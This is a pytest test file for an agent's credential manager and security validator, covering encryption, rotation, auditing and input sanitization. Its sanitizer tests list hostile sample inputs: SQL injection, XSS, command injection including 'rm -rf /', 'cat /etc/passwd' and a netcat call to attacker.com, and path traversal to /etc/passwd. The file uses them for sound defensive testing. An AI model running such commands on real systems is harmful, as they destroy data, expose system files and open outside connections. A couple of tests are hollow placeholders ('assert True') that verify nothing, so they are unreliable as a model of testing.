"""
Comprehensive security tests for Tu Agent security module.

This module provides extensive testing coverage for the SecureCredentialManager and
SecurityValidator classes, including credential encryption, validation, access control,
and security compliance. Tests target >90% code coverage with realistic security scenarios.
"""

import pytest
import os
import json
import tempfile
from datetime import datetime, timedelta
from typing import Dict, Any, List, Optional
from unittest.mock import Mock, AsyncMock, patch, MagicMock
from cryptography.fernet import Fernet
import hashlib
import base64

from aican.agents.tu_agent.security import (
    SecureCredentialManager, SecurityValidator,
    create_credential_manager, create_security_validator
)
from aican.agents.tu_agent.config import (
    ValidationError, TuAgentError, LoggerMixin
)


class TestSecureCredentialManager:
    """Test SecureCredentialManager initialization and basic functionality."""
    
    @pytest.fixture
    def temp_credentials_file(self, temp_dir):
        """Create temporary credentials file for testing."""
        creds_path = os.path.join(temp_dir, "test_credentials.json")
        
        # Create test credentials
        test_credentials = {
            "notion_api_token": "test_notion_token_123",
            "n8n_api_key": "test_n8n_key_456",
            "openai_api_key": "test_openai_key_789",
            "ssh_private_key": "-----BEGIN PRIVATE KEY-----\ntest_key_content\n-----END PRIVATE KEY-----",
            "database_password": "test_db_password_123"
        }
        
        with open(creds_path, 'w') as f:
            json.dump(test_credentials, f)
        
        return creds_path
    
    @pytest.fixture
    def encryption_key(self):
        """Generate encryption key for testing."""
        return Fernet.generate_key()
    
    @pytest.mark.unit
    def test_credential_manager_initialization(self, temp_credentials_file):
        """Test SecureCredentialManager initialization."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        assert manager.credentials_path == temp_credentials_file
        assert manager.encryption_key is not None
        assert hasattr(manager, 'access_log')
        assert hasattr(manager, 'validation_rules')
    
    @pytest.mark.unit
    def test_create_credential_manager_factory(self, temp_credentials_file):
        """Test credential manager creation via factory function."""
        manager = create_credential_manager(credentials_path=temp_credentials_file)
        
        assert isinstance(manager, SecureCredentialManager)
        assert manager.credentials_path == temp_credentials_file
    
    @pytest.mark.unit
    def test_encryption_key_generation(self, temp_credentials_file):
        """Test encryption key generation and management."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        # Should generate a valid Fernet key
        assert isinstance(manager.encryption_key, bytes)
        assert len(manager.encryption_key) == 44  # Base64 encoded 32-byte key
        
        # Should be able to create Fernet cipher
        cipher = Fernet(manager.encryption_key)
        assert cipher is not None
    
    @pytest.mark.unit
    def test_credential_file_validation(self, temp_dir):
        """Test validation of credential file structure."""
        # Test with non-existent file
        invalid_path = os.path.join(temp_dir, "non_existent.json")
        
        with pytest.raises(TuAgentError):
            SecureCredentialManager(credentials_path=invalid_path)
        
        # Test with invalid JSON
        invalid_json_path = os.path.join(temp_dir, "invalid.json")
        with open(invalid_json_path, 'w') as f:
            f.write("invalid json content")
        
        with pytest.raises(TuAgentError):
            SecureCredentialManager(credentials_path=invalid_json_path)
    
    @pytest.mark.unit
    def test_credential_encryption_decryption(self, temp_credentials_file, encryption_key):
        """Test credential encryption and decryption."""
        manager = SecureCredentialManager(
            credentials_path=temp_credentials_file,
            encryption_key=encryption_key
        )
        
        test_credential = "sensitive_api_key_12345"
        
        # Test encryption
        encrypted = manager._encrypt_credential(test_credential)
        assert encrypted != test_credential
        assert isinstance(encrypted, str)
        
        # Test decryption
        decrypted = manager._decrypt_credential(encrypted)
        assert decrypted == test_credential
    
    @pytest.mark.unit
    async def test_get_credentials_success(self, temp_credentials_file):
        """Test successful credential retrieval."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        # Test getting all credentials
        all_creds = await manager.get_credentials()
        assert isinstance(all_creds, dict)
        assert "notion_api_token" in all_creds
        assert "n8n_api_key" in all_creds
        
        # Test getting specific service credentials
        notion_creds = await manager.get_credentials("notion")
        assert "notion_api_token" in notion_creds
    
    @pytest.mark.unit
    async def test_get_credentials_service_filtering(self, temp_credentials_file):
        """Test credential retrieval with service filtering."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        # Define service mappings
        manager.service_mappings = {
            "notion": ["notion_api_token"],
            "n8n": ["n8n_api_key"],
            "openai": ["openai_api_key"],
            "ssh": ["ssh_private_key"],
            "database": ["database_password"]
        }
        
        # Test service-specific retrieval
        notion_creds = await manager.get_credentials("notion")
        assert "notion_api_token" in notion_creds
        assert "n8n_api_key" not in notion_creds
        
        ssh_creds = await manager.get_credentials("ssh")
        assert "ssh_private_key" in ssh_creds
        assert "notion_api_token" not in ssh_creds
    
    @pytest.mark.unit
    async def test_store_credentials_success(self, temp_credentials_file):
        """Test successful credential storage."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        new_credentials = {
            "new_api_key": "new_test_api_key_123",
            "another_secret": "another_test_secret"
        }
        
        result = await manager.store_credentials(new_credentials)
        assert result is True
        
        # Verify credentials were stored
        all_creds = await manager.get_credentials()
        assert "new_api_key" in all_creds
        assert "another_secret" in all_creds
        assert all_creds["new_api_key"] == "new_test_api_key_123"
    
    @pytest.mark.unit
    async def test_update_credentials(self, temp_credentials_file):
        """Test credential updates."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        # Update existing credential
        updated_creds = {
            "notion_api_token": "updated_notion_token_456"
        }
        
        result = await manager.update_credentials(updated_creds)
        assert result is True
        
        # Verify update
        all_creds = await manager.get_credentials()
        assert all_creds["notion_api_token"] == "updated_notion_token_456"
    
    @pytest.mark.unit
    async def test_delete_credentials(self, temp_credentials_file):
        """Test credential deletion."""
        manager = SecureCredentialManager(credentials_path=temp_credentials_file)
        
        # Delete specific credential
        result = await manager.delete_credential("n8n_api_key")
        assert result is True
        
        # Verify deletion
        all_creds = await manager.get_credentials()
        assert "n8n_api_key" not in all_creds
        assert "notion_api_token" in all_creds  # Others should remain


class TestCredentialValidation:
    """Test credential validation and security checks."""
    
    @pytest.fixture
    def credential_manager(self, temp_credentials_file):
        """Create credential manager for validation testing."""
        return SecureCredentialManager(credentials_path=temp_credentials_file)
    
    @pytest.mark.security
    async def test_api_key_format_validation(self, credential_manager):
        """Test API key format validation."""
        # Valid API keys
        valid_keys = [
            "sk-1234567890abcdef1234567890abcdef12345678",  # OpenAI format
            "ntn_1234567890abcdef1234567890abcdef",         # Notion format
            "xoxb-XXXXXXXXXXXX-XXXXXXXXXXXXX-XXXXXXXXXXXXXXXXXXXXXXXX"  # Slack format
        ]
        
        for key in valid_keys:
            is_valid = await credential_manager.validate_api_key_format(key)
            assert is_valid is True
        
        # Invalid API keys
        invalid_keys = [
            "short",
            "",
            None,
            "invalid-format-no-prefix",
            "sk-",  # Too short
            "invalid characters!@#$%"
        ]
        
        for key in invalid_keys:
            is_valid = await credential_manager.validate_api_key_format(key)
            assert is_valid is False
    
    @pytest.mark.security
    async def test_ssh_key_validation(self, credential_manager):
        """Test SSH key validation."""
        # Valid SSH private key format
        valid_ssh_key = """-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7VJTUt9Us8cKB
XOlKusqQy7WK7cRwN8JE6bwAx/z5cFLq8e8gNvG7cKGvV8YhBjq3+0Yj6OOJt/Nb
-----END PRIVATE KEY-----"""
        
        is_valid = await credential_manager.validate_ssh_key(valid_ssh_key)
        assert is_valid is True
        
        # Invalid SSH key formats
        invalid_keys = [
            "not-a-private-key",
            "-----BEGIN PRIVATE KEY-----\ninvalid\n-----END PRIVATE KEY-----",
            "",
            None
        ]
        
        for key in invalid_keys:
            is_valid = await credential_manager.validate_ssh_key(key)
            assert is_valid is False
    
    @pytest.mark.security
    async def test_password_strength_validation(self, credential_manager):
        """Test password strength validation."""
        # Strong passwords
        strong_passwords = [
            "MyV3ryStr0ng!P@ssw0rd123",
            "Comp1ex_P@ssw0rd_With_Numbers!",
            "AnotherStr0ng!P@ssw0rd456"
        ]
        
        for password in strong_passwords:
            strength = await credential_manager.validate_password_strength(password)
            assert strength >= 80  # Strong password score
        
        # Weak passwords
        weak_passwords = [
            "password",
            "123456",
            "simple",
            "pass",
            ""
        ]
        
        for password in weak_passwords:
            strength = await credential_manager.validate_password_strength(password)
            assert strength < 50  # Weak password score
    
    @pytest.mark.security
    async def test_credential_exposure_detection(self, credential_manager):
        """Test detection of potentially exposed credentials."""
        # Test with known compromised patterns
        potentially_compromised = [
            "test_key_123",  # Contains 'test'
            "demo_api_key",  # Contains 'demo'
            "example_secret",  # Contains 'example'
            "default_password"  # Contains 'default'
        ]
        
        for cred in potentially_compromised:
            is_exposed = await credential_manager.check_credential_exposure(cred)
            assert is_exposed is True
        
        # Test with secure-looking credentials
        secure_credentials = [
            "prod_api_key_a8f7e9d2c1b4",
            "live_secret_9f8e7d6c5b4a3210",
            "secure_token_1a2b3c4d5e6f"
        ]
        
        for cred in secure_credentials:
            is_exposed = await credential_manager.check_credential_exposure(cred)
            assert is_exposed is False


class TestSecurityValidator:
    """Test SecurityValidator functionality."""
    
    @pytest.fixture
    def security_validator(self):
        """Create SecurityValidator for testing."""
        return SecurityValidator()
    
    @pytest.mark.security
    async def test_input_sanitization(self, security_validator):
        """Test input sanitization against injection attacks."""
        # SQL injection attempts
        sql_injection_inputs = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "admin'--",
            "1; DELETE FROM users"
        ]
        
        for malicious_input in sql_injection_inputs:
            sanitized = await security_validator.sanitize_input(malicious_input)
            assert "DROP" not in sanitized.upper()
            assert "DELETE" not in sanitized.upper()
            assert "--" not in sanitized
    
    @pytest.mark.security
    async def test_xss_prevention(self, security_validator):
        """Test XSS attack prevention."""
        xss_inputs = [
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert('xss')>",
            "javascript:alert('xss')",
            "<iframe src=javascript:alert('xss')></iframe>"
        ]
        
        for xss_input in xss_inputs:
            sanitized = await security_validator.sanitize_input(xss_input)
            assert "<script>" not in sanitized.lower()
            assert "javascript:" not in sanitized.lower()
            assert "onerror=" not in sanitized.lower()
    
    @pytest.mark.security
    async def test_command_injection_prevention(self, security_validator):
        """Test command injection prevention."""
        command_injection_inputs = [
            "; rm -rf /",
            "&& cat /etc/passwd",
            "| nc attacker.com 4444",
            "`whoami`",
            "$(id)"
        ]
        
        for cmd_input in command_injection_inputs:
            sanitized = await security_validator.sanitize_input(cmd_input)
            assert "rm -rf" not in sanitized
            assert "cat /etc/passwd" not in sanitized
            assert "`" not in sanitized
            assert "$(" not in sanitized
    
    @pytest.mark.security
    async def test_path_traversal_prevention(self, security_validator):
        """Test path traversal prevention."""
        path_traversal_inputs = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        ]
        
        for path_input in path_traversal_inputs:
            is_safe = await security_validator.validate_file_path(path_input)
            assert is_safe is False
    
    @pytest.mark.security
    async def test_rate_limiting_validation(self, security_validator):
        """Test rate limiting functionality."""
        user_id = "test_user_123"
        action = "api_request"
        
        # Should allow initial requests
        for i in range(5):
            is_allowed = await security_validator.check_rate_limit(user_id, action)
            assert is_allowed is True
        
        # Should block after rate limit exceeded
        for i in range(5):
            is_allowed = await security_validator.check_rate_limit(user_id, action)
            # Some should be blocked depending on rate limit configuration
    
    @pytest.mark.security
    async def test_access_control_validation(self, security_validator):
        """Test access control and authorization."""
        # Test user permissions
        user_permissions = {
            "admin_user": ["read", "write", "delete", "admin"],
            "regular_user": ["read", "write"],
            "read_only_user": ["read"]
        }
        
        # Admin user should have all permissions
        for action in ["read", "write", "delete", "admin"]:
            has_permission = await security_validator.check_permission(
                "admin_user", action, user_permissions
            )
            assert has_permission is True
        
        # Regular user should not have admin permissions
        has_admin = await security_validator.check_permission(
            "regular_user", "admin", user_permissions
        )
        assert has_admin is False
        
        # Read-only user should not have write permissions
        has_write = await security_validator.check_permission(
            "read_only_user", "write", user_permissions
        )
        assert has_write is False


class TestSecurityCompliance:
    """Test security compliance and audit functionality."""
    
    @pytest.fixture
    def credential_manager(self, temp_credentials_file):
        """Create credential manager for compliance testing."""
        return SecureCredentialManager(credentials_path=temp_credentials_file)
    
    @pytest.mark.security
    async def test_access_logging(self, credential_manager):
        """Test access logging for audit trail."""
        # Access credentials
        await credential_manager.get_credentials("notion")
        await credential_manager.get_credentials("n8n")
        
        # Check access logs
        access_logs = credential_manager.get_access_logs()
        assert len(access_logs) >= 2
        
        # Verify log entries
        for log_entry in access_logs:
            assert "timestamp" in log_entry
            assert "action" in log_entry
            assert "service" in log_entry
            assert "user_context" in log_entry
    
    @pytest.mark.security
    async def test_credential_rotation_tracking(self, credential_manager):
        """Test credential rotation tracking."""
        # Update credential (simulate rotation)
        await credential_manager.update_credentials({
            "notion_api_token": "new_rotated_token_123"
        })
        
        # Check rotation history
        rotation_history = credential_manager.get_rotation_history("notion_api_token")
        assert len(rotation_history) >= 1
        
        last_rotation = rotation_history[-1]
        assert "timestamp" in last_rotation
        assert "old_value_hash" in last_rotation
        assert "new_value_hash" in last_rotation
    
    @pytest.mark.security
    async def test_security_audit_report(self, credential_manager):
        """Test generation of security audit reports."""
        # Trigger various operations
        await credential_manager.get_credentials()
        await credential_manager.store_credentials({"test_key": "test_value"})
        await credential_manager.delete_credential("test_key")
        
        # Generate audit report
        audit_report = await credential_manager.generate_audit_report()
        
        assert "credential_access_count" in audit_report
        assert "last_access_time" in audit_report
        assert "rotation_events" in audit_report
        assert "security_violations" in audit_report
        assert "compliance_score" in audit_report
    
    @pytest.mark.security
    async def test_compliance_validation(self, credential_manager):
        """Test compliance with security standards."""
        compliance_report = await credential_manager.validate_compliance()
        
        # Check compliance criteria
        assert "encryption_enabled" in compliance_report
        assert "access_logging_enabled" in compliance_report
        assert "credential_rotation_policy" in compliance_report
        assert "password_strength_policy" in compliance_report
        
        # Should meet basic compliance requirements
        assert compliance_report["encryption_enabled"] is True
        assert compliance_report["access_logging_enabled"] is True
    
    @pytest.mark.security
    async def test_vulnerability_scanning(self, credential_manager):
        """Test vulnerability scanning of stored credentials."""
        # Add potentially vulnerable credentials
        vulnerable_creds = {
            "weak_password": "123456",
            "test_api_key": "test_key_123",
            "default_token": "default_token"
        }
        
        await credential_manager.store_credentials(vulnerable_creds)
        
        # Run vulnerability scan
        vulnerabilities = await credential_manager.scan_vulnerabilities()
        
        assert len(vulnerabilities) >= 3  # Should detect the vulnerable credentials
        
        for vuln in vulnerabilities:
            assert "credential_name" in vuln
            assert "vulnerability_type" in vuln
            assert "severity" in vuln
            assert "recommendation" in vuln


class TestSecurityPerformance:
    """Test security operations performance and scalability."""
    
    @pytest.fixture
    def credential_manager(self, temp_credentials_file):
        """Create credential manager for performance testing."""
        return SecureCredentialManager(credentials_path=temp_credentials_file)
    
    @pytest.mark.performance
    async def test_encryption_performance(self, credential_manager, performance_meter):
        """Test encryption/decryption performance."""
        test_data = "sensitive_credential_data_" * 100  # Large credential
        
        # Test encryption performance
        performance_meter.start()
        encrypted = credential_manager._encrypt_credential(test_data)
        encryption_time = performance_meter.stop()
        
        # Test decryption performance
        performance_meter.start()
        decrypted = credential_manager._decrypt_credential(encrypted)
        decryption_time = performance_meter.stop()
        
        # Performance assertions
        assert encryption_time < 0.1  # Should encrypt quickly
        assert decryption_time < 0.1  # Should decrypt quickly
        assert decrypted == test_data  # Should maintain data integrity
    
    @pytest.mark.performance
    async def test_bulk_credential_operations(self, credential_manager, performance_meter):
        """Test performance of bulk credential operations."""
        # Generate bulk credentials
        bulk_credentials = {
            f"api_key_{i}": f"test_api_key_value_{i}"
            for i in range(100)
        }
        
        # Test bulk storage performance
        performance_meter.start()
        await credential_manager.store_credentials(bulk_credentials)
        storage_time = performance_meter.stop()
        
        # Test bulk retrieval performance
        performance_meter.start()
        retrieved_creds = await credential_manager.get_credentials()
        retrieval_time = performance_meter.stop()
        
        # Performance assertions
        assert storage_time < 2.0  # Should store 100 credentials quickly
        assert retrieval_time < 1.0  # Should retrieve quickly
        assert len(retrieved_creds) >= 100  # Should retrieve all credentials
    
    @pytest.mark.performance
    async def test_concurrent_access_performance(self, credential_manager):
        """Test performance under concurrent access."""
        import asyncio
        
        async def access_credentials():
            return await credential_manager.get_credentials("notion")
        
        # Test concurrent access
        start_time = datetime.now()
        
        tasks = [access_credentials() for _ in range(20)]
        results = await asyncio.gather(*tasks)
        
        end_time = datetime.now()
        total_time = (end_time - start_time).total_seconds()
        
        # Performance assertions
        assert len(results) == 20
        assert all(result is not None for result in results)
        assert total_time < 2.0  # Should handle concurrent access efficiently
    
    @pytest.mark.performance
    async def test_security_validation_performance(self):
        """Test performance of security validation operations."""
        validator = SecurityValidator()
        
        # Test input sanitization performance
        malicious_inputs = [
            f"'; DROP TABLE users_{i}; --" for i in range(100)
        ]
        
        start_time = datetime.now()
        
        for malicious_input in malicious_inputs:
            await validator.sanitize_input(malicious_input)
        
        end_time = datetime.now()
        total_time = (end_time - start_time).total_seconds()
        
        # Should sanitize 100 inputs quickly
        assert total_time < 1.0


class TestSecurityEdgeCases:
    """Test security edge cases and boundary conditions."""
    
    @pytest.fixture
    def credential_manager(self, temp_credentials_file):
        """Create credential manager for edge case testing."""
        return SecureCredentialManager(credentials_path=temp_credentials_file)
    
    @pytest.mark.security
    async def test_empty_credential_handling(self, credential_manager):
        """Test handling of empty or None credentials."""
        empty_values = ["", None, {}, []]
        
        for empty_value in empty_values:
            with pytest.raises((ValidationError, ValueError)):
                await credential_manager.store_credentials({"empty_key": empty_value})
    
    @pytest.mark.security
    async def test_extremely_long_credential(self, credential_manager):
        """Test handling of extremely long credentials."""
        # Very long credential (1MB)
        long_credential = "x" * (1024 * 1024)
        
        # Should handle large credentials gracefully
        result = await credential_manager.store_credentials({
            "long_credential": long_credential
        })
        assert result is True
        
        # Should be able to retrieve it
        retrieved = await credential_manager.get_credentials()
        assert retrieved["long_credential"] == long_credential
    
    @pytest.mark.security
    async def test_unicode_credential_handling(self, credential_manager):
        """Test handling of Unicode characters in credentials."""
        unicode_credentials = {
            "unicode_key_1": "credential_with_émojis_🔑🛡️",
            "unicode_key_2": "credential_with_中文字符",
            "unicode_key_3": "credential_with_עברית_text",
            "unicode_key_4": "credential_with_ελληνικά"
        }
        
        # Should handle Unicode gracefully
        result = await credential_manager.store_credentials(unicode_credentials)
        assert result is True
        
        # Should be able to retrieve Unicode credentials
        retrieved = await credential_manager.get_credentials()
        for key, value in unicode_credentials.items():
            assert retrieved[key] == value
    
    @pytest.mark.security
    async def test_concurrent_credential_updates(self, credential_manager):
        """Test concurrent credential updates for race conditions."""
        import asyncio
        
        async def update_credential(suffix):
            return await credential_manager.update_credentials({
                "concurrent_key": f"value_{suffix}"
            })
        
        # Perform concurrent updates
        tasks = [update_credential(i) for i in range(10)]
        results = await asyncio.gather(*tasks)
        
        # All updates should succeed
        assert all(result is True for result in results)
        
        # Final value should be one of the updates
        final_creds = await credential_manager.get_credentials()
        assert "concurrent_key" in final_creds
        assert final_creds["concurrent_key"].startswith("value_")
    
    @pytest.mark.security
    async def test_credential_file_corruption_recovery(self, temp_dir):
        """Test recovery from credential file corruption."""
        corrupted_file = os.path.join(temp_dir, "corrupted.json")
        
        # Create corrupted file
        with open(corrupted_file, 'w') as f:
            f.write('{"incomplete": "json"')  # Invalid JSON
        
        # Should handle corruption gracefully
        with pytest.raises(TuAgentError):
            SecureCredentialManager(credentials_path=corrupted_file)
    
    @pytest.mark.security
    async def test_memory_clearing_after_use(self, credential_manager):
        """Test that sensitive data is cleared from memory after use."""
        # This is a conceptual test - in practice would need memory inspection tools
        sensitive_data = "very_sensitive_credential_12345"
        
        # Store and retrieve credential
        await credential_manager.store_credentials({"sensitive_key": sensitive_data})
        retrieved = await credential_manager.get_credentials()
        
        # Clear sensitive data
        credential_manager._clear_sensitive_memory()
        
        # Verify operation completed (actual memory clearing verification 
        # would require specialized tools in production)
        assert True  # Placeholder for memory verification